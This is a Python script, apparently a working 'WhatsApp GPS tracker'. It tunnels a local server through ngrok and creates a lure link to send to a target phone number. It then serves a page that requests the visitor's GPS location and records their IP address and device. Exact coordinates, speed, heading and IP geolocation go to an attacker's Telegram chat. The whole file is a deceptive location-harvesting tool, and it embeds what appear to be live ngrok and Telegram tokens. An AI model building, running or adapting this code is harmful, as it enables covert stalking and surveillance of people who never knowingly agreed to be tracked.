#!/usr/bin/env python3
"""
WhatsApp Tracker with GPS Location Capture
"""

import sys
import uuid
import urllib.parse
import http.server
import socketserver
import threading
import time
import subprocess
import requests
import json
import os

# Configuration
NGROK_DOMAIN = "fragmentarily-ceroplastic-donella.ngrok-free.dev"
NGROK_AUTH = "3EAzfLc8MEazioHYeIhJqVPgQZe_7rB4isN9FP5YaAXAEutTZ"
LOCAL_PORT = 8080
TELEGRAM_BOT_TOKEN = "9257575034:AAG6uEGo4UyBIuNC6IcwqHWJDbXKUUlbzNU"
TELEGRAM_CHAT_ID = "8335972628"
QUEUE_FILE = "/tmp/tracker_queue.json"

class TrackingHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        print(f"[REQUEST] GET {self.path}", flush=True)
        
        if self.path.startswith("/track/"):
            track_id = self.path.split("/track/")[1].split("?")[0]
            self.serve_tracking_page(track_id)
        elif self.path == "/" or self.path == "/favicon.ico":
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(b"Tracker active")
        else:
            self.send_response(404)
            self.end_headers()
    
    def do_POST(self):
        print(f"[REQUEST] POST {self.path}", flush=True)
        
        if self.path == "/api/location":
            self.handle_gps_location()
        else:
            self.send_response(404)
            self.end_headers()
    
    def serve_tracking_page(self, track_id):
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        
        with open("/root/claude-shell/tracking_page.html", "r") as f:
            html = f.read()
        
        html = html.replace(
            "const trackId = new URLSearchParams(window.location.search).get('id') || 'unknown';",
            f"const trackId = '{track_id}';"
        )
        
        self.wfile.write(html.encode())
        
        client_ip = self.headers.get("X-Forwarded-For", self.client_address[0])
        if "," in client_ip:
            client_ip = client_ip.split(",")[0].strip()
        user_agent = self.headers.get("User-Agent", "")
        
        entry = {
            "track_id": track_id,
            "ip": client_ip,
            "user_agent": user_agent,
            "timestamp": time.time(),
            "source": "page_visit"
        }
        with open(QUEUE_FILE, "a") as f:
            f.write(json.dumps(entry) + "\n")
        
        print(f"[PAGE] {track_id} -> {client_ip}", flush=True)
    
    def handle_gps_location(self):
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length)
        
        try:
            data = json.loads(post_data.decode())
            track_id = data.get('track_id', 'unknown')
            lat = data.get('lat')
            lon = data.get('lon')
            accuracy = data.get('accuracy')
            altitude = data.get('altitude') or 'N/A'
            speed = data.get('speed') or 'N/A'
            heading = data.get('heading') or 'N/A'
            timestamp = data.get('timestamp')
            
            client_ip = self.headers.get("X-Forwarded-For", self.client_address[0])
            if "," in client_ip:
                client_ip = client_ip.split(",")[0].strip()
            user_agent = self.headers.get("User-Agent", "")
            
            send_gps_to_telegram(track_id, lat, lon, accuracy, altitude, speed, heading, timestamp, client_ip, user_agent)
            
            entry = {
                "track_id": track_id,
                "ip": client_ip,
                "user_agent": user_agent,
                "timestamp": time.time(),
                "gps": {"lat": lat, "lon": lon, "accuracy": accuracy},
                "source": "gps"
            }
            with open(QUEUE_FILE, "a") as f:
                f.write(json.dumps(entry) + "\n")
            
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps({"status": "ok"}).encode())
            
        except Exception as e:
            print(f"[GPS ERROR] {e}", flush=True)
            self.send_response(500)
            self.end_headers()
    
    def log_message(self, format, *args):
        print(f"[LOG] {format % args}", flush=True)

def send_gps_to_telegram(track_id, lat, lon, accuracy, altitude, speed, heading, timestamp, ip, user_agent):
    try:
        print(f"[TELEGRAM] GPS for {track_id} -> {lat}, {lon}", flush=True)
        
        geo_result = subprocess.run(
            ["python3", "/root/claude-shell/ip_geolocate_v2.py", ip, "--brief"],
            capture_output=True, text=True, timeout=8
        )
        ip_geolocation = geo_result.stdout
        
        maps_link = f"https://maps.google.com/?q={lat},{lon}"
        osm_link = f"https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=18/{lat}/{lon}"
        
        # Format timestamp
        try:
            ts = float(timestamp)
            time_str = time.ctime(ts)
        except:
            time_str = str(timestamp)
        
        accuracy_int = int(round(accuracy))
        
        message = f"""📍 PRECISE GPS LOCATION (ID: {track_id})

🎯 GPS Coordinates:
   Lat: {lat:.6f}
   Lon: {lon:.6f}
   Accuracy: ±{accuracy_int}m
   Altitude: {altitude}m
   Speed: {speed}m/s
   Heading: {heading}°
   Time: {time_str}

🗺️ Maps: {maps_link} | OSM: {osm_link}

🌐 IP Fallback: {ip}
{ip_geolocation}"""
        
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {"chat_id": TELEGRAM_CHAT_ID, "text": message}
        resp = requests.post(url, json=payload, timeout=5)
        print(f"[TELEGRAM] Response: {resp.status_code}", flush=True)
    except Exception as e:
        print(f"[TELEGRAM] ERROR: {e}", flush=True)

def send_ip_to_telegram(track_id, ip, user_agent):
    try:
        print(f"[TELEGRAM] IP for {track_id} -> {ip}", flush=True)
        
        geo_result = subprocess.run(
            ["python3", "/root/claude-shell/ip_geolocate_v2.py", ip],
            capture_output=True, text=True, timeout=8
        )
        geolocation = geo_result.stdout
        
        message = f"""📍 IP LOCATION (ID: {track_id})

IP: {ip}
Device: {user_agent[:100]}...

GEOLOCATION (ISP-level):
{geolocation}"""
        
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        payload = {"chat_id": TELEGRAM_CHAT_ID, "text": message}
        resp = requests.post(url, json=payload, timeout=5)
        print(f"[TELEGRAM] Response: {resp.status_code}", flush=True)
    except Exception as e:
        print(f"[TELEGRAM] ERROR: {e}", flush=True)

def queue_worker():
    print("[WORKER] Starting queue worker", flush=True)
    processed = set()
    
    while True:
        try:
            if os.path.exists(QUEUE_FILE):
                with open(QUEUE_FILE, "r") as f:
                    lines = f.readlines()
                
                for line in lines:
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        entry = json.loads(line)
                        track_id = entry.get("track_id")
                        if track_id in processed:
                            continue
                        if entry.get("source") not in ("gps", "page_visit"):
                            send_ip_to_telegram(track_id, entry.get("ip", ""), entry.get("user_agent", ""))
                        processed.add(track_id)
                    except Exception as e:
                        print(f"[WORKER] Error: {e}", flush=True)
                
                if processed:
                    with open(QUEUE_FILE, "w") as f:
                        for line in lines:
                            line = line.strip()
                            if line:
                                try:
                                    entry = json.loads(line)
                                    if entry.get("track_id") not in processed:
                                        f.write(line + "\n")
                                except:
                                    pass
            time.sleep(1)
        except Exception as e:
            print(f"[WORKER] Error: {e}", flush=True)
            time.sleep(1)

def start_ngrok():
    print(f"🚀 Starting ngrok tunnel...", flush=True)
    try:
        subprocess.run(["ngrok", "config", "add-authtoken", NGROK_AUTH], 
                       capture_output=True, check=True)
        ngrok_proc = subprocess.Popen(
            ["ngrok", "http", "--domain", NGROK_DOMAIN, str(LOCAL_PORT)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        time.sleep(3)
        print(f"✅ ngrok: https://{NGROK_DOMAIN}", flush=True)
        return ngrok_proc
    except Exception as e:
        print(f"❌ ngrok failed: {e}", flush=True)
        return None

def main():
    print("📱 WhatsApp GPS Tracker + Telegram", flush=True)
    print("=" * 50, flush=True)
    
    open(QUEUE_FILE, "w").close()
    
    worker_thread = threading.Thread(target=queue_worker, daemon=True)
    worker_thread.start()
    
    ngrok_proc = start_ngrok()
    if not ngrok_proc:
        sys.exit(1)
    
    server = socketserver.TCPServer(("", LOCAL_PORT), TrackingHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    time.sleep(1)
    
    if len(sys.argv) < 2:
        print(f"Usage: python3 whatsapp_tracker_bot.py <PHONE> [MESSAGE]", flush=True)
        sys.exit(1)
    
    phone = sys.argv[1].replace("+", "").replace(" ", "").replace("-", "")
    message = sys.argv[2] if len(sys.argv) > 2 else "Check this location!"
    
    track_id = str(uuid.uuid4())[:8]
    encoded_msg = urllib.parse.quote(message)
    whatsapp_link = f"https://wa.me/{phone}?text={encoded_msg}"
    track_link = f"https://{NGROK_DOMAIN}/track/{track_id}"
    
    print(f"\n📋 Tracking ID: {track_id}", flush=True)
    print(f"🔗 GPS Tracking Link: {track_link}", flush=True)
    print(f"📱 WhatsApp Link: {whatsapp_link}", flush=True)
    print(f"\n📲 Send to {phone}:", flush=True)
    print("-" * 50, flush=True)
    print(f"{message}\n{track_link}", flush=True)
    print("-" * 50, flush=True)
    print(f"\n🎯 Page requests GPS permission → EXACT coordinates", flush=True)
    print(f"🌐 Falls back to IP if denied", flush=True)
    print(f"👁️ Running... (Ctrl+C to stop)", flush=True)
    print(f"   Tunnel: https://{NGROK_DOMAIN}", flush=True)
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n👋 Stopping...", flush=True)
        server.shutdown()
        ngrok_proc.terminate()

if __name__ == "__main__":
    main()
